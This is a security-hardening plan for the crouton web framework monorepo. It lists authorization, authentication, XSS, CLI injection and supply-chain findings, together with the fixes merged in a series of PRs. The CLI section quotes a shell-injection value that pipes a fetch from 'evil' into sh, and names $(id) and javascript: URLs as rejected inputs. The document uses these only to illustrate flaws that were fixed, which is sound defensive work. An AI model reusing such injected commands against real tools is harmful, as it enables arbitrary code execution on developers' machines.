# Plan: crouton framework security hardening

|                  |                                                                                |
| ---------------- | ------------------------------------------------------------------------------ |
| **Status**       | 🔄 Phases 1, 2, 4, 5 merged (#710, #712, #714, #715); Phases 3, 6 in review (#713, #716) |
| **Scope**        | The published `@ghentcdh/crouton-*` packages + the apps/templates they generate |
| **Last updated** | 2026-11-30                                                                     |
| **Related**      | `~/.opencode/plan/plan-security-hardening.md` (smartparrot deployment — consumer side) |

---

## Context

Static review of the whole monorepo: the framework packages (`crouton-api`, `crouton-core`,
`crouton-prisma`, `crouton-vue`, `crouton-ui-vue`, `crouton-forms-vue`, `crouton-editor-vue`,
`crouton-cli`, `crouton-codegen`, `create-crouton`, `add-crouton`, `crouton-mcp`), the auth libs
(`libs/auth`, `libs/auth-nest`, `libs/auth-vue`, `packages/crouton-auth`), the example app, CI,
and dependencies.

**The core insight: crouton is a framework, so its _defaults_ are the security boundary for every
app built with it.** A gap here is not one app's problem — it is replicated into every scaffolded
project. That is why the items below are ordered by "how many downstream apps are affected", not by
how clever the exploit is.

**What is already good** (keep it, don't regress):

- No hardcoded session secret; `getSessionSecret()` returns `undefined` when unset
  (`libs/auth/src/lib/session.ts:10`) and startup **refuses to boot** if OAuth2 login is configured
  without `CROUTON_AUTH_SECRET` (`libs/auth-nest/src/lib/auth-middleware.guard.ts:32-37`).
- Session JWTs pin the algorithm and check issuer + audience
  (`session.ts:34` — `algorithms: ['HS256']`), so `alg:none` / HS-RS confusion is blocked.
- Auth roles come only from the verified token, never from request bodies (no `x-role` trust).
- Generic 500 handler — Prisma errors / stack traces are not leaked
  (`http-exception.filter.ts:13-40`).
- Publish uses OIDC trusted publishing; no long-lived npm token, no secrets in workflows.
- MCP server is read-only (no `child_process`, no file writes).
- Several link renderers already use `rel="noopener noreferrer"`.

---

## Decisions to confirm

| # | Topic                      | Recommendation                                                                                                                                            |
| - | -------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------- |
| 1 | Fail-closed authorization  | **Yes** — when an auth provider/security config exists, a resource with no `security` metadata should require authentication, with an explicit `public` opt-out. Breaking change (see release notes). |
| 2 | Scope of the fail-closed change | Library behavior **and** generated templates, so new projects are secure by default.                                                                  |
| 3 | Page-size cap              | Server-enforced max (e.g. 200) + keep default 20. Configurable per resource.                                                                              |
| 4 | Session storage            | Keep `localStorage` for now (documented), add a BFF/httpOnly-cookie option later.                                                                          |
| 5 | Delivery                   | One branch `claude/feat/framework-security`, one commit per section, one PR (or split Phase 1 into its own PR for a faster security alpha).                       |

---

## Phase 1 — Fail-closed authorization + object-level bugs (highest leverage) — ✅ done (PR #710, merged)

These four items fix issues that affect **every** downstream app. Ship them together as a security
alpha.

### 1.1 Make `CroutonSecurityGuard` fail closed — ✅ done (PR #710)

**Why:** today a resource is public unless it explicitly declares `security` _and_ the app/provider
sets a default. Configuring an auth provider protects nothing by itself. The bundled example proves
it: it has an auth provider, **0 of 5 resources declare `security`**, and no `defaultSecurity` — so
every CRUD route is unauthenticated.

**Where:** `packages/crouton-api/src/lib/crud/security/crouton-security.guard.ts:17-34`
and the wiring in `packages/crouton-api/src/lib/crud/crud-controller.factory.ts:143-151` +
`packages/crouton-api/src/lib/crouton-api.module.ts:88-94`.

Current (fail-open):

```ts
// No metadata or explicitly public → allow.
if (!sec || 'public' in sec) return true;
```

Proposed:

```ts
const sec = Reflect.getMetadata(CROUTON_SECURITY, context.getHandler()) as SecurityConfig | undefined;
// Explicit public opt-out still wins.
if (sec && 'public' in sec) return true;
// No metadata: only allow when security is not enabled for this app.
if (!sec) {
  if (!this.securityEnabled) return true; // no auth configured → framework is in "open" mode
  // security is enabled → require authentication (fail closed)
  return this.authenticatedGuard.canActivate(context);
}
// ...named guards as today...
```

**Wiring:** pass `securityEnabled` (`crouton-api.module.ts:90`) and an `AuthenticatedGuard`
instance into the guard (constructor injection, not `new cls()` — see 1.1a).
`crud-controller.factory.ts` should continue to attach metadata only when a `security` block exists;
absence now means "authenticated required", not "public".

**Migration / escape hatch:** add `security.default = { public: true }` (or a documented
`security.allowUnsecured: true`) for apps that intentionally run open, and print a one-line startup
warning when that is in effect. Update `docs/guide/2.resources/security.md` and
`docs/guide/3.backend/authentication.md:101`.

**1.1a — guard instantiation bypasses DI.** `crouton-security.guard.ts:29` does `new cls()`, so
app-supplied guards with constructor dependencies break (and may misbehave rather than fail closed).
Resolve guards from the Nest container / `SecurityGuardRegistry` instead of `new`.

**1.1b — dev-only endpoints have no security metadata.** `register-schema-endpoints.ts`
(`GET /resource-columns`, `PATCH /resource.json`, `GET|PUT /resource-json-raw`) and
`dev-resources.controller.ts` are gated only by `IS_DEV`. Attach `CROUTON_SECURITY` (authenticated,
ideally admin) to them too, so enabling the editor never grants unauthenticated file writes.

### 1.2 Fix the cross-parent child-update IDOR — ✅ done (PR #710)

**Why:** `updateChild` scopes only by the child's own id, so `PATCH /<parentA>/:id/<child>/:childId`
can modify a child that belongs to `parentB`. `findOneChild` and `deleteChild` scope by the parent
foreign key; `updateChild` is the inconsistent one.

**Where:** `packages/crouton-api/src/lib/crud/data-access/write.repository.ts:394-398`

```ts
const result = await childModel.update({
  where: { [sub.idField ?? DEFAULT_ID_FIELD]: id }, // ← parent FK missing
  data: prepared,
});
```

Add the parent scope like `deleteChild` does:

```ts
where: {
  [sub.idField ?? DEFAULT_ID_FIELD]: id,
  ...(sub.foreignKey ? { [sub.foreignKey]: parentIdFromRequest(request) } : {}),
},
```

Add a regression test (parent A's token cannot patch parent B's child → 404/403).

### 1.3 Validate child create/update bodies — ✅ done (PR #710)

**Why:** child routes register a bare `@Body()` — no `ZodValidationPipe`, no field stripping — so a
client can set any scalar child column (including FKs / primary keys).

**Where:** `register-create.ts:52-56` (`childCreate`) and
`register-write-operation.ts:52-57` (`childWriteProperties`).

**Fix:** mirror the parent path — build a child create/update Zod schema (reuse
`schema.helpers.ts` / `pickByColumns`) and apply `bodyDecorator(childSchema)`. If no schema can be
derived, strip to the known writable columns of the sub-resource instead of passing the raw body.

### 1.4 Resources without a `schema.ts` must still be safe — ✅ done (PR #710)

**Why:** `crud-controller.factory.ts:87-95` returns a bare `@Body()` when `schemaFor()` is
`undefined`, so `kind:"custom"` and misconfigured prisma resources take the raw body straight to
`WriteRepository.create/update`. The loader (`loader/index.ts:84-99`) and
`resource-config.validator.ts` do not require a `schema.ts`.

**Fix (pick one, document it):**

- Require a schema for `create`/`update` at boot (fail validation), **or**
- Auto-derive a permissive-but-whitelisted schema from the resource's writable columns.

**Implemented:** auto-derive — `WritableFieldsPipe` whitelists to the writable columns. A resource
with neither a Zod schema nor columns can only have keys dropped, not whitelisted (follow-up if seen).

Also note there is **no `.strict()` anywhere** — unknown keys are stripped by Zod's default, which
is the safe behavior; keep it and add a test asserting unknown keys are dropped.

### 1.5 Cap `pageSize` — ✅ done (PR #710)

**Why:** `RequestSchema` (`packages/crouton-core/src/lib/request/request.model.ts:8-24`) uses
`positive()` with no maximum, and the value goes straight to Prisma `take`/`skip`
(`read.repository.ts:233-238`). `?pageSize=1000000000` is an easy DoS.

**Implemented:** global `MAX_PAGE_SIZE = 10000` (per-resource override and `page` offset cap deferred).

**Fix:** add `.max(...)` to `pageSize` (default cap 200, overridable per resource) and cap `page`
(e.g. a max offset). Update `PositiveRequestNumber` usage in
`packages/crouton-core/src/lib/request/zod.types.ts:3-4`. Return 400 on violation.

---

### Phase 1 — what shipped (PR #710, branch `claude/feat/framework-security`)

| Item | Commit | What changed | Deviation from the proposal above |
| ---- | ------ | ------------ | --------------------------------- |
| 1.1 | `feat(crouton-api)!: fail closed when security is enabled` | `CroutonSecurityGuard`: `{ public: true }` → allow; named guards → run; **no metadata on a crouton-owned controller** → run `authenticated` (403 if that guard is not registered). New class marker `@CroutonSecured()` (`CROUTON_SECURED_CONTROLLER`) on every CRUD controller and on `DevResourcesController` (covers 1.1b). Startup `WARN` when the effective default security is `{ public: true }`. Docs: `2.resources/security.md` (precedence step 4 = fail closed, "Secure by default" callout). | Fail-closed is scoped by the **class marker**, not a global `securityEnabled` check — the guard is an `APP_GUARD`, so without the marker it would also lock `AuthController` (login), status and `/_app/layout`. Escape hatch is the existing `security.default` / provider `defaultSecurity: { public: true }`; no new `allowUnsecured` flag. |
| 1.1a | `fix(crouton-api): resolve security guards without ModuleRef` | Guards are no longer `new cls()`. `SecurityGuardRegistry` is provided via `useFactory` with `inject: guardRegistry.classes()`; `withInstances()` stores the container-built instances, `instance(name)` returns them. | First attempt injected `ModuleRef` into the guard → `UnknownDependenciesException` at boot in the example app (e2e). Replaced by the factory approach; verified by booting the example backend. |
| — | (in 1.1 commit) | Example `auth-providers/dev/auth-provider.json` gets `"defaultSecurity": { "public": true }` — its frontend has no login, so e2e would otherwise get 401 everywhere. | Example opts out instead of adding per-resource security + e2e login (follow-up). |
| 1.2 | `fix(crouton-api): scope child update by parent foreign key` | `updateChild` `where` = `{ id, [foreignKey]: parentId }` (skipped for `manyToMany`, same as `findOneChild`). Spec: `write.repository.child-scope.spec.ts`. | — |
| 1.3 + 1.4 | `fix(crouton-api): whitelist child and schema-less write bodies` | New `writable-fields.ts`: `pickWritableFields()` / `WritableFieldsPipe` keep only declared, non-computed columns (minus `creatable:false` on create, `updatable:false` + id on update); non-object body → 400. `bodyDecorator(schema, op)` falls back to the pipe when there is no Zod schema. `operations/child-write-body.ts` applies it to child create/update, always dropping the parent FK (and the id on update), allowing `childInclude` relation writes. Spec asserts Zod path strips unknown keys. | Chose "auto-derive whitelist" over "require schema at boot". Many-to-many child *create* (a connect: `{ value: { id } }` / `{ id }` / bare id) is passed through unchanged — whitelisting it broke connects (e2e `many-to-many.spec.ts`). Child bodies are whitelisted by columns, not a Zod schema. A resource with neither schema nor columns only gets `drop` applied (known gap). |
| 1.5 | `fix(crouton-core): cap list pageSize …` + `raise MAX_PAGE_SIZE to 10000` | `MAX_PAGE_SIZE = 10000` exported from `request.model.ts`; `RequestSchema.pageSize` `.max(MAX_PAGE_SIZE)` → 400 above. Docs: `layout.md` pageSize row. | Cap is **10000** (not 200 — too tight for existing clients). Global only: per-resource override and `page`/offset cap deferred. `loadAll` keeps 500-row pages. |

**Verified:** `lint,typecheck,test` for crouton-api / crouton-core / crouton-vue; example backend booted via `node --import tsx/esm src/main.ts`: `/_app/layout` 200, `/crouton/status.json` 200, `/book?pageSize=1000` → 400 (under the earlier 200 cap; 10000 cap covered by `page-size.spec.ts`); with the example opt-out removed `/book` → 401 without token, 200 with the dev bearer token.

**Still open for Phase 1:** migration guide entry + CHANGELOG/SECURITY.md for the breaking change; e2e test for a resource without `security` → 401.

---

## Phase 2 — Authentication / session — ✅ done (PR #712, merged)

### 2.1 OAuth2 `state` + callback binding (login CSRF / session fixation) — ✅ done (PR #712)

- **No `state` is sent** by the OAuth2 guard/strategies
  (`libs/auth-nest/src/lib/strategies/*.strategy.ts`, `provider-oauth2.guard.ts:11-25`) — documented
  as unsupported (`docs/guide/3.backend/authentication.md:67-69`).
- **The frontend stores any `#token=`** from the callback without tying it to a login the browser
  started: `packages/crouton-vue/src/composables/useCrouton.ts:410-416` →
  `setSessionToken(sessionToken)`.

**Fix:** generate a random `state` per login, store it in `sessionStorage`, validate it on callback;
and bind the callback token to that attempt (nonce) so an attacker cannot force a victim's browser
to adopt the attacker's session. Update the docs (remove the "not sent yet" caveat).

### 2.2 Keycloak audience check — ✅ done (PR #712)

`libs/auth/src/lib/presets.ts:24-31` sets `rolesClaim` but no `audience`, so `verifier.ts:32` never
validates `aud` — a token minted for any client in the same realm is accepted. Add an `audience`
(or `azp` allow-list) to the Keycloak preset. Also pass an explicit `algorithms` allow-list to
`jwtVerify` in `libs/auth/src/lib/verifier.ts:20-42` as defense in depth.

### 2.3 Stop swallowing verifier errors — ✅ done (PR #712)

`libs/auth-nest/src/lib/auth-middleware.guard.ts:57-66` catches **all** verifier/JWKS errors and
continues with `req.user = undefined`, returning `true`. Combined with fail-open (1.1) a broken
verifier silently turns guarded routes public and outages are hidden.

**Fix:** distinguish "no token" (leave unauthenticated) from "token present but verification failed"
(401). Log verification failures.

### 2.4 `roles.byEmail` should require a verified email — ✅ done (PR #712)

`libs/auth/src/lib/claim-mapping.ts:46-51` grants roles purely on the `email` claim, with the
`email_verified === false` rejection applied only when `allowedDomains` is configured
(`claim-mapping.ts:68-74`). Require `email_verified === true` before applying `byEmail` roles.

### 2.5 Document the token model (and plan a BFF option) — ✅ done (PR #712; BFF itself still open)

Session JWT + OIDC tokens live in `localStorage` (`libs/auth-vue/src/lib/use-auth.ts:6,104,126-129`),
so any XSS steals a full session. Keep for now, document loudly, and offer an httpOnly-cookie/BFF
integration in a later release. (Cross-reference the consumer plan `plan-security-hardening.md` §2/§7.)

---

### Phase 2 — what shipped (PR #712, branch `claude/feat/security-phase2-auth-main`, based on `main`)

| Item | Commit | What changed | Deviation from the proposal above |
| ---- | ------ | ------------ | --------------------------------- |
| 2.4 | `fix(auth)!: require email_verified for roles.byEmail` | `mapClaims` applies `byEmail` only when `email_verified === true`. Docs updated. | **Breaking for Microsoft Entra**, whose tokens usually omit `email_verified` → use `rolesClaim` (app roles) there. |
| 2.2 | `fix(auth): pin keycloak tokens to the client and allow-list algorithms` | New preset field `authorizedParty`; Keycloak sets it to the client id; verifier requires `azp === clientId` or `aud` ∋ clientId. `jwtVerify` gets an asymmetric `algorithms` allow-list (`OIDC_ALGORITHMS`). | `azp` instead of `audience`: Keycloak access tokens carry `aud: "account"`, so a plain audience check would reject valid tokens. |
| 2.3 | `fix(auth-nest): surface verifier failures instead of swallowing them` | Verifier: token errors (expired, bad signature, alg, claims, no matching key) → `null`; anything else (JWKS unreachable/timeout) is rethrown. Middleware: `UnauthorizedException` → anonymous + `WARN` when a bearer was sent; any other error → `ERROR` log + **503**. Docs section "Invalid tokens and verifier failures". | Invalid tokens do **not** get 401 at the middleware: the frontend probes `/_app/auth` with its stored token, so an expired token would disable login. Protected routes still 401 via the fail-closed guard (1.1, PR #710). |
| 2.1 | `fix(auth)!: bind server-side OAuth2 logins to the browser with state` | `auth-vue`: random base64url `state` per server login in `sessionStorage`, sent as `/login?state=`; `consumeLoginState()` one-shot check. `crouton-vue` callback only adopts `#token=` when state matches (else `/auth/login?error=invalid_state`). `auth-nest`: login requires a well-formed `state` (400 otherwise), forwarded via `getAuthenticateOptions`; callback echoes it into the fragment. `passport-openidconnect` gets a stateless `echoStateStore` (its default needed express-session). | State is generated by the browser and verified there (stateless backend) instead of a server-side store; no separate nonce. **Breaking:** frontend + backend must be upgraded together. Not tested against a live IdP (unit tests + dev provider only). |
| 2.5 | `docs(auth): document the token model` | "Token model & security" table in `3.backend/authentication.md` (storage, state binding, revocation = TTL, secret rotation, CSP advice). | BFF/httpOnly cookie remains a follow-up. |

**Verified:** `lint,typecheck,test` for auth, auth-nest, auth-vue, crouton-vue, crouton-api; example backend: `/_app/auth` 200 with no / invalid bearer (warn logged), `/_app/me` with dev token 200.

---

## Phase 3 — Browser / XSS surface — ✅ done, in review (PR #713)

### 3.1 URL scheme allow-list + `noopener` — ✅ done (PR #713)

`packages/crouton-vue/src/resource/resource.actions.ts:308-317,436-439` does
`window.location.href = href` / `window.open(href, '_blank')` where `href` comes from
`resource.json` and is validated only as `z.string()`
(`packages/crouton-core/src/lib/resource/TableAction.schema.ts:37`). A `javascript:` href executes;
`window.open` lacks `noopener`.

**Fix:**

- Constrain `href`/`uri` in the schema to an allow-list of schemes (`http`, `https`, `mailto`, and
  relative paths) — a `z.string().refine(isSafeUrl)` in `TableAction.schema.ts`.
- Add `'noopener,noreferrer'` to every `window.open` call site.

### 3.2 `target="_blank"` without `rel` — ✅ done (PR #713)

`packages/crouton-ui-vue/src/collapse/CollapseRow.vue:11-15,25-29` — add
`rel="noopener noreferrer"` (as `text.cell.vue` already does) and validate the scheme.

### 3.3 Sanitize the Markdown toolbar `v-html` — ✅ done (PR #713)

`packages/crouton-ui-vue/src/form/text/Markdown.vue:23` renders `action.label` with `v-html`. Default
labels are static and safe, but it is a public prop. Sanitize (e.g. a tiny allow-list) or switch to
slots.

### 3.4 CSV formula injection — ✅ done (PR #713)

`packages/crouton-vue/src/csv/csv.ts:67-81` quotes/escapes `"` but does not neutralize leading
`=`, `+`, `-`, `@`. Prefix such cells with `'` (CWE-1236).

---

### Phase 3 — what shipped (PR #713, branch `claude/fix/security-phase3-browser`)

| Item | Commit | What changed | Deviation from the proposal above |
| ---- | ------ | ------------ | --------------------------------- |
| 3.1 | `fix(crouton-core,crouton-vue): allow-list link action URL schemes` | New `isSafeUrl()` in crouton-core (`utils/safe-url.ts`): relative / `{placeholder}` / `http` / `https` / `mailto` / `tel`; control chars stripped first (`java\tscript:`). `JsonLinkActionSchema.href` refined with it (JSON schemas regenerated). `resource.actions.ts` re-checks the **substituted** href at runtime (placeholders come from row data) and blocks + warns; both `window.open` calls use `noopener,noreferrer`. | Runtime check added on top of the schema refine, because `{field}` placeholders are filled from user data after validation. |
| 3.2 | `fix(crouton-ui-vue,crouton-forms-vue): safe target=_blank links` | `CollapseRow.vue`: `rel="noopener noreferrer"`, links only for http(s)/mailto/`/`/`#`/`?` (else plain text). `LinkValue.vue` (forms-vue read-only display): record value only becomes a link when `isSafeUrl`. | **Extra finding:** `LinkValue.vue` rendered a stored field value as `href` unchecked → stored `javascript:` XSS; not in the original review. crouton-ui-vue has no crouton-core dependency, so `CollapseRow` carries a small inline check instead of importing `isSafeUrl`. |
| 3.3 | `fix(crouton-ui-vue)!: render Markdown toolbar labels as text` | `ToolbarAction.label` rendered as text; new optional `class` (defaults: `B` + `font-bold`, `I` + `italic`). | Replaced `v-html` instead of sanitising. **Breaking** for custom actions with HTML labels. |
| 3.4 | `fix(crouton-vue): neutralise formulas in CSV export` | Cells starting with `=`, `+`, `-`, `@`, tab or CR get a `'` prefix; plain numbers (`-12`, `-1.234,5`) untouched. | — |

**Verified:** e2e `authors/controls/markdown.spec.ts` › toolbar test (B/I visible as text, bold toggles) passes locally; `crouton-core:build` (schema drift = description only) + `lint,typecheck,test` for crouton-core, crouton-vue, crouton-ui-vue, crouton-forms-vue.

---

## Phase 4 — CLI / codegen injection — ✅ done (PR #714, merged)

### 4.1 Shell injection in `create-crouton` — ✅ done (PR #714)

`packages/create-crouton/src/runner.ts:563` interpolates `prefix` (from `--prefix`) into an
`execSync` shell string; `cleanPath` (`runner.ts:59-67`) blocks `..`/absolute paths but not shell
metacharacters → `--prefix 'x; curl evil|sh'` runs arbitrary commands.

**Fix:** use `execFileSync(pmExec(pm,'crouton'), ['update','resources','--yes', ...(prefix?['--project',prefix]:[])], {...})`.
Same treatment for `packages/crouton-codegen/src/prisma-shell.ts:62` (drop `shell: true` on Windows
by resolving `.cmd` explicitly).

### 4.2 Validate the project name — ✅ done (PR #714)

`packages/create-crouton/src/runner.ts:253-261` never validates `name`, unlike
`add-project.ts:50,143-156` (`NAME_RE = /^[a-z][a-z0-9-]*$/`). A name with `../` escapes the target
dir, and template rendering (`lib/render.ts:4-8`) is non-escaping, so `"`/newlines inject into
generated `package.json`/`nx.json`/compose/Dockerfiles. Apply `NAME_RE` and escape template values.

### 4.3 `create datasource` flags bypass validation — ✅ done (PR #714)

`packages/crouton-cli/src/create-datasource/runner.ts:66-89` validates `--name` only in the
interactive prompt; the flag path is unvalidated and flows into paths and generated TypeScript
(`datasource-scaffold.ts:98,128`). `--url-env` is interpolated unescaped into generated code
(`datasource-scaffold.ts:181,224`). Validate both with the same name regex / env-var regex.

### 4.4 `serializeSchemaTs` interpolation — ✅ done (PR #714)

`packages/crouton-codegen/src/serialize.ts:13-17` interpolates `exportName`/`importPath` into
generated TS unescaped. Config-controlled today, but escape/validate before it becomes reachable.

---

### Phase 4 — what shipped (PR #714, branch `claude/fix/security-phase4-cli`)

| Item | Commit | What changed | Deviation from the proposal above |
| ---- | ------ | ------------ | --------------------------------- |
| 4.1 | `fix(create-crouton): reject shell metacharacters in layout paths and names` + `fix(crouton-codegen): quote spawn args when Windows needs a shell` | `cleanPath` (all layout flags incl. `--prefix`) only allows `[A-Za-z0-9._/-]`. `runProcess` quotes args for cmd.exe when `shell: true` (Windows). | **Validate at the boundary instead of `execFileSync`**: `pnpm`/`npx` are `.cmd` shims on Windows and Node refuses to spawn `.cmd` without a shell (CVE-2024-27980), so `shell: true` cannot be dropped there. `%VAR%` expansion is not neutralised (`ponytail:` note) — args are developer paths. |
| 4.2 | (same create-crouton commit) | `runCreate` rejects names not matching `PROJECT_NAME_RE = /^[a-z0-9][a-z0-9._-]*$/` (npm-style). | No escaping added to `render()`: every interpolated user value (name, layout paths) is now charset-restricted, so nothing can break out. |
| 4.3 | `fix(crouton-cli): validate create datasource --name and --url-env flags` | `--name` checked with the prompt's regex; `--url-env` must be an env var name (`/^[A-Za-z_][A-Za-z0-9_]*$/`). | — |
| 4.4 | `fix(crouton-codegen): refuse unsafe values in serializeSchemaTs` | `exportName` must be a JS identifier; `importPath` may not contain `'`, `\`, CR/LF → throws. | Reject instead of escape (keeps single-quote output byte-identical for existing files). |

**Verified:** `lint,typecheck,test` for create-crouton (no test target), crouton-cli, crouton-codegen, crouton-api; regex sanity check (`x; curl evil\|sh`, `$(id)`, backticks, spaces rejected). **Not run:** `node tools/scaffold-smoke.mjs`.

---

## Phase 5 — Generated templates & runtime middleware — ✅ done (PR #715, merged)

### 5.1 CORS allow-list in templates — ✅ done (PR #715)

`app.enableCors()` with no options ships in `create-crouton/templates/regular/src/main.ts.tmpl:12`,
the nx template, and the example `main.ts:20` — reflects any origin. Replace with an explicit
`origin` allow-list derived from an env var (see consumer plan §6 for a ready helper pattern).

### 5.2 Helmet + rate limiting — ✅ done (PR #715)

No `helmet`, no `@nestjs/throttler` anywhere. Add both to the generated templates (and document
them), with sane defaults.

### 5.3 Dev editor gating — ✅ done (PR #715)

Reinforce 1.1b: `CROUTON_SCHEMA_EDITOR` must be independent of `NODE_ENV` but **always** behind
auth, and the docs should state "never set in a reachable environment".

---

### Phase 5 — what shipped (PR #715, branch `claude/feat/security-phase5-templates`)

| Item | Commit | What changed | Deviation from the proposal above |
| ---- | ------ | ------------ | --------------------------------- |
| 5.1 | `feat(create-crouton): secure-by-default backend templates` | Both backend templates (regular + nx) and the example: `enableCors()` → CORS **off** unless `CORS_ORIGINS` (comma-separated allow-list) is set. | No "allow localhost in dev" fallback: the frontend reaches the API through the same-origin `/api` proxy, so CORS is not needed by default. |
| 5.2 | (same commit) | Templates: `helmet({ contentSecurityPolicy: false, crossOriginResourcePolicy: cross-origin })`; `ThrottlerModule` + global `ThrottlerGuard`, 600 req/min/IP (`RATE_LIMIT_PER_MINUTE`); `TRUST_PROXY` → Express `trust proxy`. Deps `helmet@^8.3.0`, `@nestjs/throttler@^6.8.0` as literal ranges (crouton itself doesn't use them, so `template-deps.spec` allows literals). Docs: "Production hardening" in `3.backend/index.md`. | CSP off on the API (Swagger UI needs inline scripts; CSP belongs on the frontend host). **Example app not given helmet/throttler** — e2e fires many parallel requests from one IP. `.env.example` templates not updated (vars documented in the guide instead). |
| 5.3 | `feat(crouton-api): warn when the schema editor runs without auth` | Startup `WARN` when `CROUTON_SCHEMA_EDITOR` is on and no auth provider / `security` config exists. "Never enable on a reachable host" callout in `5.tooling/resource-editor.md`. | Flag was already independent of `NODE_ENV`; with security enabled the editor routes already fail closed (1.1), so only the warning + docs were missing. |

**Verified:** `lint,typecheck,test` for crouton-api, crouton-cli (incl. `template-deps.spec`), create-crouton, book-collection-backend; `node tools/scaffold-smoke.mjs` → "Scaffold smoke OK" (build + typecheck + lint of a generated nx app with the new main.ts / app.module.ts).

---

## Phase 6 — Repo & supply chain hygiene — ✅ done except dependency overrides, in review (PR #716)

- **`.gitignore` has no `.env` pattern** (verified) yet real `.env` files are committed
  (`examples/book-collection/.env`, `apps/backend/.env`, `.env.e2e`). Add `.env` / `.env.*`
  (keep `!.env.example`), `git rm --cached` the committed ones.
- **Delete the stale `package-lock.json`** (Nx starter artifact) — only `pnpm-lock.yaml` is real;
  dual lockfiles make `npm audit` report a phantom tree.
- **Dependency advisories:** `pnpm audit` currently reports **9 high / 11 moderate / 2 low**
  (vite, js-yaml, cross-spawn, tmp, effect — mostly via `crouton-cli > prisma-case-format >
  @prisma/internals`). Bump where possible; track the rest.
- `pnpm-workspace.yaml`: set `minimumReleaseAge` (e.g. 1440) instead of `0`; review the
  `@scarf/scarf` build-script allow (telemetry).
- **Pin GitHub Actions** to SHAs *(decided against — version tags kept, see Phase 6 table)* (`actions/*@vN` and `GhentCDH/crouton/...@main`). The shared
  reusable workflows interpolate `${{ inputs.* }}` directly into `run:` — safe for this repo's
  callers (constants) but dangerous for downstream consumers; pass via `env:`/args.
- Consider a `crouton-*` package-level `SECURITY.md` note that generated apps must review
  CORS/guards (SECURITY.md exists but could call out the defaults).

---

### Phase 6 — what shipped (PR #716, branch `claude/chore/security-phase6-hygiene`)

| Item | Commit | What changed | Deviation from the proposal above |
| ---- | ------ | ------------ | --------------------------------- |
| `.env` | `chore: ignore .env files` | `.gitignore`: `.env`, `.env.*`, keeping `!.env.example`, `!*.tmpl` and the three example fixtures. | **Example `.env` files stay tracked** — they hold only a sqlite `DATABASE_URL` + `PORT` (no secrets) and `book-collection-backend` uses `examples/book-collection/.env` as `envFile`; untracking would break `serve`/e2e. |
| lockfile | `chore: remove stale package-lock.json` | Deleted. | — |
| pnpm | `chore: require a day of release age and drop scarf build script` | `minimumReleaseAge: 1440`; `@scarf/scarf` build disabled (`allowBuilds: false`, removed from `onlyBuiltDependencies`). | ⚠️ The current lockfile has 2 entries published < 24 h ago (`baseline-browser-mapping@2.11.41`, `source-map-js@1.3.0`) → `pnpm install --frozen-lockfile` fails **until ~2026-11-30 23:00 UTC**; re-run CI after that. |
| Actions | `ci: pin third-party actions to commit SHAs` → reverted in `ci: keep GitHub Actions on version tags` | Command inputs (`install-command`, `post-build`, `build-command`) documented as constant-only. | **SHA pinning dropped by decision** — actions stay on version tags (`@vN`) for readability; Dependabot keeps them current. Accepted risk: a moved/compromised tag runs new code. Command inputs are not moved to `env:` — they *are* shell commands, so `env` + `eval` would add nothing. |
| SECURITY.md | `docs: update SECURITY.md supported versions and secure defaults` | Supported versions → `0.2.x` / rc; new "Secure defaults" section. | Describes defaults from #712 (sessions) and #715 (templates) — merge after those. |
| Advisories | — | **Not done.** All 22 are transitive (`prisma-case-format` → `@prisma/internals`, `@vuepress/bundler-vite` → vite 7.1, `@prisma/config` → effect, test-only glob/minimatch). Planned same-major overrides: `cross-spawn@<7.0.5 → ^7.0.6`, `tmp@<0.2.6 → ^0.2.7`, `js-yaml@>=4 <4.3.2 → ^4.3.2`, `vite@>=7 <7.3.7 → ^7.3.7`, `effect@>=3 <3.22.1 → ^3.22.1`. | ⏳ Blocked by the new release-age policy (lockfile can't re-resolve until the two fresh packages age); apply in a follow-up. `uuid@3`, `js-yaml@3`, glob/minimatch need major bumps → track upstream. |

---

## Phase 7 — Filter/sort allow-list by default — ✅ done, in review (PR #717)

Appendix item "Filter/sort not allow-listed by default" (🟡 Medium), added for 0.2.0.

| Item | What changed | Deviation |
| ---- | ------------ | --------- |
| filter | `queryableFields()` in `read.repository.ts`: `findAll.filter` when set, else declared + calculated column ids; `assertFiltersAllowed` uses it. Relation paths must be listed in full. | Resources with **no** columns stay open (nothing to derive from). |
| sort | `safeSort` only allows declared + calculated columns (`declaredFields`, root of the path) — not the `findAll.filter` list, which limits filtering only. | Unknown sort is dropped silently, not 400. Relation sort checked on the root only. |
| child | Child list filters checked against the child's fields / `findAll.filter` (was the parent's). | — |

---

## Verification / test plan

- **Unit:** fail-closed guard (no metadata + security enabled → 401); `updateChild` cross-parent →
  not found; child body with unknown/extra keys stripped; `pageSize` over cap → 400; URL scheme
  reject (`javascript:`); CSV neutralizes `=`/`+`/`-`/`@`; `create-crouton` rejects a
  metacharacter name/prefix.
- **e2e (example app):** add a resource with no `security` and assert 401; assert existing
  authenticated flows still pass; assert dev endpoints require auth when editor is on.
- **CLI:** a fixture test that runs `create-crouton` with a malicious `--prefix`/name and asserts no
  shell execution and no path escape.
- **Manual:** `pnpm audit`; `curl` a generated app from an unlisted origin → no
  `Access-Control-Allow-Origin`; confirm no `.env` in `git status` after the ignore fix.

---

## Release & migration notes

- **Phase 1 is a breaking change** (fail-closed). Per the repo's 0.x policy this is a **minor**
  bump with a migration guide entry (`migrate-to-*` style) explaining the `security.default` /
  `public` opt-out and the new default.
- Provide a codemod or clear docs for existing apps: "if you relied on public-by-default, set
  `security: { default: { public: true } }` (not recommended) or add per-resource `security`".
- Update `SECURITY.md` supported-versions table and `CHANGELOG.md`.
- Consider shipping Phase 1 as its own alpha so consumers can adopt the security default quickly.

---

## Accepted risks / out of scope for this plan

- Stateless session tokens (logout is client-side; no revocation list) — TTL-bounded; document.
- `localStorage` token storage — documented; BFF/httpOnly is a follow-up, not this plan.
- `computed.sql` is developer-authored and string-interpolated into `$queryRawUnsafe`
  (`sql.helpers.ts:55-134`); values are bound params. Only a risk if combined with the dev editor
  writing `resource.json` on a reachable host — mitigated by 1.1b/5.3.
- Third-party dependency advisories with no crouton-specific impact are reported upstream.
- MCP `validate` accepts arbitrary paths and `introspect_model` builds an unescaped `RegExp`
  (`crouton-mcp/src/index.ts:151-152,196-198`) — low impact (local, read-only); fix opportunistically.

---

## Appendix — findings index (file:line)

| Severity    | Finding                                           | Location                                                                                     |
| ----------- | ------------------------------------------------- | -------------------------------------------------------------------------------------------- |
| 🔴 Critical | Fail-open authorization                           | `crouton-security.guard.ts:23-24`; `crouton-api.module.ts:90-94`; `crud-controller.factory.ts:143-151` |
| 🔴 Critical | Cross-parent child update (IDOR)                  | `write.repository.ts:394-398`                                                                |
